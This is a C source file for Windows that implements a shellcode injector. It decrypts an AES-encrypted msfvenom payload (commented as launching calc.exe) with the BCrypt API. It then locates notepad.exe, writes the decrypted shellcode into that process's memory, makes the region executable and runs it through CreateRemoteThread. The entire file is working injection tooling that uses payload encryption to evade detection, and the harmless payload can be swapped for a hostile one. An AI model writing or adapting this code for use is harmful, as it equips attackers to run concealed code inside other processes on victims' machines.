#include <stdio.h>
#include <windows.h>
#include <bcrypt.h>
#include <TlHelp32.h>

#pragma comment(lib, "Bcrypt.lib")

// Encrypted with AesBCryptEncryptor 
// msfvenom -p windows/x64/exec CMD=calc.exe -f c

BYTE Encrypted[] =
"\x2f\xa8\x78\x49\xd4\x0b\xc6\x0a\xdc\x01\x27\xb2\xef\x93"
"\x35\xcb\xd7\x69\xf8\xb5\xd0\x68\x70\x20\x40\xc0\x86\x64"
"\xf3\xab\x0a\x8f\x92\xa5\xd7\x43\xf8\xc5\xaa\x1a\xe8\x70"
"\x76\x54\x9a\xd6\xe8\xf0\xb9\x0c\x23\x5f\x45\xff\x95\x85"
"\x0d\x25\x2d\x6b\x84\xb2\x15\xaa\x02\x43\x30\x25\x29\x36"
"\x5d\x76\x13\xdf\x26\x60\xd2\xfa\xa9\x9b\x22\xb7\x5d\x6b"
"\xe0\xc7\x2e\x44\x9a\x5d\xc2\x93\x1f\xb8\x8b\x7f\x4d\x6b"
"\x3c\xb1\x1a\x4d\x2f\xf8\x07\xbc\x3d\x2d\x43\xda\x29\x3a"
"\x30\x1e\xb0\x41\x03\xb2\xab\x5e\x3d\xc0\x75\xec\x89\x25"
"\x9e\x61\x80\xf6\xce\x7b\x9d\x33\x44\x73\xd0\xb1\xc1\x5c"
"\x19\xce\x5a\xfc\xc4\x08\xb5\x62\x86\xf9\xce\xc6\x52\x69"
"\x6d\x1d\x71\x48\xe5\x93\x5a\x5d\x10\xd1\x3d\x76\xd3\xb1"
"\x52\x5c\xbb\xc3\xc8\x8b\xcf\x38\x04\xb4\x38\x25\xdd\x7c"
"\x72\xeb\xf9\x55\xcc\xb7\xfb\x52\xd1\x00\xb2\xbe\x55\xe3"
"\x4f\xa9\x95\x04\x0e\x2a\x70\xa3\x38\x62\xe6\x2c\xb0\x5c"
"\x68\xc6\xa3\x99\x88\xd5\xad\xe7\xf4\xf1\xb6\x25\x98\x78"
"\x59\xa0\x23\x15\x35\x09\x1b\xe3\x27\x85\x21\xf4\xf9\xad"
"\x95\x9d\xba\xec\xa4\x7a\xfa\x45\x9b\xee\x8c\x04\xee\x42"
"\x8a\x42\x8a\x9e\x11\x01\x83\x60\x54\x18\xcb\xa3\x3a\x37"
"\xf6\x91\x99\x88\x14\xdc\x45\x29\x71\x28\x03\x15\x1e\xa7"
"\x39\x49\x24\xc2\x7e\x25\x71\x3c";

// Key
BYTE key[32] = {
	0x00, 0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77,
	0x88, 0x99, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF,
	0x01, 0x23, 0x45, 0x67, 0x89, 0xAB, 0xCD, 0xEF,
	0xFE, 0xDC, 0xBA, 0x98, 0x76, 0x54, 0x32, 0x10
};

// Initilization Vector
BYTE iv[16] = {
	0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF, 0x00, 0x11,
	0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88, 0x99
};

// Decrypt func
BOOL AesDecryptor(IN PBYTE key, IN SIZE_T szKey, IN PBYTE iv, IN SIZE_T szIv, IN PBYTE buf, IN SIZE_T szBuf, OUT PBYTE plain) {
	NTSTATUS status;
	BCRYPT_ALG_HANDLE hAlgHandle = NULL;
	BCRYPT_KEY_HANDLE hKeyHandle = NULL;

	BYTE tempIv[16] = { 0 };
	for (size_t i = 0; i < szIv; i++)
	{
		tempIv[i] = iv[i];
	}


	// Open Handle to Alg Provider
	status = BCryptOpenAlgorithmProvider(&hAlgHandle, BCRYPT_AES_ALGORITHM, NULL, 0);
	if (!BCRYPT_SUCCESS(status)) {
		printf("[!] Error opening Algorithm Handle, 0x%08X", status);
		goto _END_OF_FUNC;
	}

	// Set handle to CBC Chaining mode
	status = BCryptSetProperty(hAlgHandle, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_CBC, sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
	if (!BCRYPT_SUCCESS(status)) {
		printf("[!] Error setting Algorithm Handle, 0x%08X", status);
		goto _END_OF_FUNC;
	}

	// Get object length for Heap Allocation
	DWORD dwObj = 0;
	ULONG cbResult = 0;
	status = BCryptGetProperty(hAlgHandle, BCRYPT_OBJECT_LENGTH, (PUCHAR)&dwObj, sizeof(dwObj), &cbResult, 0);
	if (!BCRYPT_SUCCESS(status)) {
		printf("[!] Error getting object length, 0x%08X\n", status);
		goto _END_OF_FUNC;
	}

	// Allocate the necessary heap memory
	PBYTE AllocMem = NULL;
	AllocMem = (PBYTE)HeapAlloc(GetProcessHeap(), 0, dwObj);
	if (AllocMem == NULL) {
		printf("[!] Failed to Allocate memory, %lu\n", GetLastError());
		goto _END_OF_FUNC;
	}

	// Generate Symmetric Key and store in our buffer.
	status = BCryptGenerateSymmetricKey(hAlgHandle, &hKeyHandle, AllocMem, dwObj, key, (ULONG)szKey, 0);
	if (!BCRYPT_SUCCESS(status)) {
		printf("[!] Failed generating symmectric key, 0x%08X\n", status);
		HeapFree(GetProcessHeap(), 0, AllocMem);
		goto _END_OF_FUNC;
	}

	// Get the length of the plain text ouput
	ULONG cbPlainSize = 0;
	status = BCryptDecrypt(hKeyHandle, buf, (ULONG)szBuf - 1, NULL, tempIv, (ULONG)szIv, NULL, 0, &cbPlainSize, BCRYPT_BLOCK_PADDING);
	if (!BCRYPT_SUCCESS(status)) {
		printf("[!] Failed obtaining PlainSize,0x%08X\n", status);
		HeapFree(GetProcessHeap(), 0, AllocMem);
		goto _END_OF_FUNC;
	}

	// Allocate the length of plain text to the Heap and Decrypt the cipher text
	PBYTE pCipher = (PBYTE)HeapAlloc(GetProcessHeap(), 0, cbPlainSize);
	status = BCryptDecrypt(hKeyHandle, buf, (ULONG)szBuf - 1, NULL, iv, (ULONG)szIv, pCipher, cbPlainSize, &cbPlainSize, BCRYPT_BLOCK_PADDING);
	if (!BCRYPT_SUCCESS(status)) {
		printf("[!] Failed decrypting, 0x%08X\n", status);
		HeapFree(GetProcessHeap(), 0, pCipher);
		HeapFree(GetProcessHeap(), 0, AllocMem);
		goto _END_OF_FUNC;
	}

	// Store the plaintext shellcode
	for (size_t i = 0; i < cbPlainSize; i++) {
		plain[i] = pCipher[i];
	}

	HeapFree(GetProcessHeap(), 0, AllocMem);
	HeapFree(GetProcessHeap(), 0, pCipher);
	return TRUE;
_END_OF_FUNC:
	if (hKeyHandle) {
		BCryptDestroyKey(hKeyHandle);
	}
	if (hAlgHandle) {
		BCryptCloseAlgorithmProvider(hAlgHandle, 0);
	}
	return FALSE;
}

int GetPidByName(WCHAR* ProcName) {
	PROCESSENTRY32W pe32 = { 0 };
	pe32.dwSize = sizeof(PROCESSENTRY32W);
	
	HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (hSnap == INVALID_HANDLE_VALUE) {
		printf("[+] Error taking snapshot, %lu\n", GetLastError());
		return -1;
	}

	BOOL res = Process32FirstW(hSnap, &pe32);
	if (!res) {
		printf("[!] Error finding process's, %lu\n", GetLastError());
		return -1;
	}

	do {
		if (wcscmp(pe32.szExeFile, ProcName) == 0) {
			printf("[+] Process found\n");
			return pe32.th32ProcessID;
		}
	} while (Process32NextW(hSnap, &pe32));

	return -1;
}


int main() {
	BYTE plain[sizeof(Encrypted)] = {0};
	HANDLE hProc = NULL;
	BOOL res = FALSE;
	PVOID pAlloc = NULL;

	res = AesDecryptor(key, sizeof(key), iv, sizeof(iv), Encrypted, sizeof(Encrypted), plain);
	if (!res) {
		printf("[!] Decryption failed, %lu\n", GetLastError());
		return -1;
	}
	size_t size = sizeof(plain);

	int pid = GetPidByName(L"notepad.exe");
	
	hProc = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE, FALSE, pid);
	if (hProc == NULL) {
		printf("[!] Error opening process, %lu\n", GetLastError());
		return -1;
	}

	pAlloc = VirtualAllocEx(hProc, NULL, sizeof(plain), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	if (pAlloc == NULL) {
		printf("[!] Error Allocating memory, %lu\n", GetLastError());
		CloseHandle(hProc);
		return -1;
	}

	SIZE_T bytesWritten = 0;
	res = WriteProcessMemory(hProc, pAlloc, plain, size, &bytesWritten);
	if (!res) {
		printf("[!] Failed writing memory, %lu\n", GetLastError());
		return -1;
	}

	DWORD oldProtect = 0;
	res = VirtualProtectEx(hProc, pAlloc, size, PAGE_EXECUTE_READ, &oldProtect);
	if (res == 0){
		printf("[!] Error changing memory region to RX, %lu", GetLastError());
		CloseHandle(hProc);
		return -1;
	}

	HANDLE hThread = CreateRemoteThread(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)pAlloc, 0, 0, 0);
	if (!hThread) {
		printf("[!] Failed creating thread, %lu\n", GetLastError());
		CloseHandle(hProc);
		return -1;
	}

	printf("[!!!] Executing thread\n");

	WaitForSingleObject(hThread, INFINITE);
	CloseHandle(hProc);
	CloseHandle(hThread);
	return 1;
}
